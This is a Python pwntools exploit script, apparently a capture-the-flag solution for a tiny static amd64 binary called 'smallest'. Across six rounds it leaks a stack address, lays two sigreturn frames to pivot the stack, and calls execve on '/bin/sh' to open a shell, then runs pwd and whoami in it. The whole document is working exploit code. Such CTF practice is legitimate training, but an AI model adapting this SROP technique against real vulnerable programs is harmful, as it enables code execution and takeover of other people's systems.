#!/usr/bin/env python3
"""Independent SROP solution for the 408-byte amd64 static challenge `smallest`.

Six rounds under native Ubuntu/WSL2 x86_64:
  1. seed three `start` addresses
  2. patch one byte to start+3 so read returns 1 -> write(1, rsp, 0x400) leak
  3. lay SigreturnFrame #1: read(0, stack_addr, 0x400) and rsp=stack_addr
  4. send exactly 15 bytes -> first rt_sigreturn, stack pivot and second read
  5. lay SigreturnFrame #2 + trailing "/bin/sh\\0" at known new stack
  6. send 15 bytes again -> second rt_sigreturn restores execve registers

Run from the directory containing ./smallest. context.arch=amd64 must be set
before constructing SigreturnFrame. On the validation host the frame is 304 B.
"""
from pwn import *
import time

context.arch = "amd64"
context.os = "linux"
context.log_level = "info"

START = 0x4000B0
SYSCALL = 0x4000BE
t0 = time.time()


def mark(msg):
    print(f"[{time.time() - t0:5.2f}s] {msg}", flush=True)


io = process("./smallest")
mark("process started pid=" + str(io.pid))

# Round 1: three start qwords; leave envp[0] at S0+24 untouched.
io.send(p64(START) * 3)
mark("round1: sent 3*start = 24 B")
time.sleep(1.0)

# Round 2: one byte changes second start to start+3; read returned 1 -> write.
io.send(b"\xb3")
mark("round2: sent 1-byte patch")
leak = io.recvn(0x400, timeout=6)
mark("received leak len=" + str(len(leak)))
print("leak first 24 bytes =", leak[:24].hex())
assert len(leak) == 0x400
assert u64(leak[:8]) == START, "first qword should be third start"
stack_addr = u64(leak[8:16])
mark("stack_addr = " + hex(stack_addr))
assert 0x7F0000000000 <= stack_addr < 0x800000000000
time.sleep(0.3)

# Round 3: frame1 performs read(0, stack_addr, 0x400), sets rsp=stack_addr.
f1 = SigreturnFrame()
f1.rax = constants.SYS_read
f1.rdi = 0
f1.rsi = stack_addr
f1.rdx = 0x400
f1.rsp = stack_addr
f1.rip = SYSCALL
frame1 = bytes(f1)
print("frame1 len =", len(frame1))
payload3 = p64(START) + b"a" * 8 + frame1
mark("round3: send start + 8B slot + frame1, len=" + str(len(payload3)))
assert len(payload3) == 320
io.send(payload3)
time.sleep(1.0)

# Round 4: exactly 15 B => rax=15 and ret lands on syscall; rsp at frame1.
trigger = p64(SYSCALL) + b"b" * 7
mark("round4: send 15 B trigger, len=" + str(len(trigger)))
assert len(trigger) == 15
io.send(trigger)
time.sleep(1.0)

# Round 5: at new stack put start + reserved slot + frame2 + "/bin/sh\0".
f2 = SigreturnFrame()
f2.rax = constants.SYS_execve
f2.rsi = 0
f2.rdx = 0
f2.rsp = stack_addr
f2.rip = SYSCALL
frame2_len = len(bytes(f2))  # 304 on validation host
binsh_addr = stack_addr + 0x10 + frame2_len
f2.rdi = binsh_addr  # must be assigned BEFORE final bytes(f2) serialization
payload5 = p64(START) + b"b" * 8 + bytes(f2) + b"/bin/sh\x00"
print("frame2 len =", frame2_len, "binsh_addr =", hex(binsh_addr))
print("payload5 len =", len(payload5))
assert len(payload5) == 0x10 + frame2_len + 8
assert u64(payload5[:8]) == START
assert payload5[binsh_addr - stack_addr:] == b"/bin/sh\x00"
mark("round5: send new stack: start + slot + frame2 + /bin/sh")
io.send(payload5)
time.sleep(1.0)

# Round 6: second rt_sigreturn restores rax=59 etc, syscall performs execve.
mark("round6: send second 15 B trigger")
io.send(trigger)
time.sleep(1.5)
io.send(b"echo HELLO_FROM_MY_SROP; pwd; whoami; exit\n")
mark("shell commands sent")
out = io.recvall(timeout=6)
mark("captured bytes len=" + str(len(out)))
print("========== captured output ==========")
print(out.decode("utf-8", "replace"))
print("=====================================")
print("child exit code =", io.poll(block=True))
